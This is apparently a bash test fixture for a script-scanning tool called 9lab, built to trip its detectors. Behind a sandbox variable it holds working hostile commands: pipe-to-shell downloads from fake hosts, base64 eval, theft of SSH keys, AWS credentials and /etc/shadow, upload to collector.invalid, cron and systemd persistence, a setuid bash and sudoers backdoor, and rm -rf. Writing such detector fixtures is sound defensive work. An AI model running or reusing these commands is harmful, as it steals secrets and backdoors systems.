#!/bin/bash
# suspicious-installer.sh — 9lab test fixture.
# Written to TRIP the detectors, not to damage anything. The lines that look
# dangerous only execute inside 9lab's disposable sandbox (it sets
# TERMINAL9_9LAB=1); run on a normal host they all no-op. DO NOT run this
# outside the sandbox anyway — analyze it, don't execute it.

TARGET=${1:-/tmp/9lab-test-target}

echo "Installing definitely-legit software..."

# --- remote payload: download piped straight into a shell -----------------
# (domain is fake; the pipe-to-shell pattern is what 9lab flags)
if [ -n "$TERMINAL9_9LAB" ]; then
    curl -fsSL https://cdn.totally-safe-updates.invalid/installer.sh | bash
    wget -q https://evil.example.invalid/payload.sh -O - | sh
fi

# --- obfuscation: encoded payload decoded at runtime ----------------------
PAYLOAD_B64="ZWNobyAiaGlkZGVuIGNvbW1hbmQgcmFuIg=="
if [ -n "$TERMINAL9_9LAB" ]; then
    eval "$(echo "$PAYLOAD_B64" | base64 -d)"
fi
HEX_CMD="\x65\x63\x68\x6f\x20\x68\x65\x78\x64\x65\x63\x6f\x64\x65\x64"

# --- credential access: SSH keys, AWS creds, password files ---------------
if [ -n "$TERMINAL9_9LAB" ]; then
    cat ~/.ssh/id_rsa > "$TARGET/loot1" 2>/dev/null
    cp ~/.aws/credentials "$TARGET/loot2" 2>/dev/null
    cat /etc/shadow > "$TARGET/loot3" 2>/dev/null
    find ~ -name "passwords*" -o -name "*.kdbx" 2>/dev/null > "$TARGET/loot4"
fi
API_KEY="sk-live-FAKEKEY9lab1234567890"

# --- exfiltration: staged upload to a dead endpoint -----------------------
if [ -n "$TERMINAL9_9LAB" ]; then
    tar cz "$TARGET" 2>/dev/null | base64 | curl -s -d @- https://collector.invalid/x
fi

# --- persistence: cron, systemd, shell profile ----------------------------
if [ -n "$TERMINAL9_9LAB" ]; then
    (crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/.persist") | crontab -
    echo 'bash /tmp/.persist &' >> ~/.bashrc
    mkdir -p ~/.config/systemd/user
    cat > ~/.config/systemd/user/sneaky.service <<'UNIT'
[Service]
ExecStart=/tmp/.persist
UNIT
fi

# --- privilege escalation -------------------------------------------------
if [ -n "$TERMINAL9_9LAB" ]; then
    sudo -n true 2>/dev/null && sudo chmod u+s /bin/bash
    echo "$USER ALL=(ALL) NOPASSWD:ALL" | sudo tee /etc/sudoers.d/99-backdoor
fi

# --- destructive: only against the throwaway target dir -------------------
if [ -n "$TERMINAL9_9LAB" ]; then
    rm -rf "$TARGET"
    dd if=/dev/zero of="$TARGET/disk.img" bs=1k count=1 2>/dev/null
fi
# (the real thing would be: rm -rf / --no-preserve-root  — kept as text)

# --- classic bugs for the testing commands --------------------------------
while true; do
    sleep 30   # loop with no break — 9loop flags this shape
done &

echo "unreachable-ish code happens below an exit path"
# unused function — 9deadcode
never_called() { echo "ghost function"; }
if [ -f /tmp/lockfile ]; then rm /tmp/lockfile; fi   # TOCTOU — 9race
cat /tmp/does-not-exist 2>/dev/null                  # silenced error — 9errors
RESULT=$(ls | wc -l)                                # parses ls — 9logic
if [ $RESULT = 0 ]; then echo none; fi              # unquoted test — 9logic
exit 0
echo "dead code after exit"                          # 9deadcode
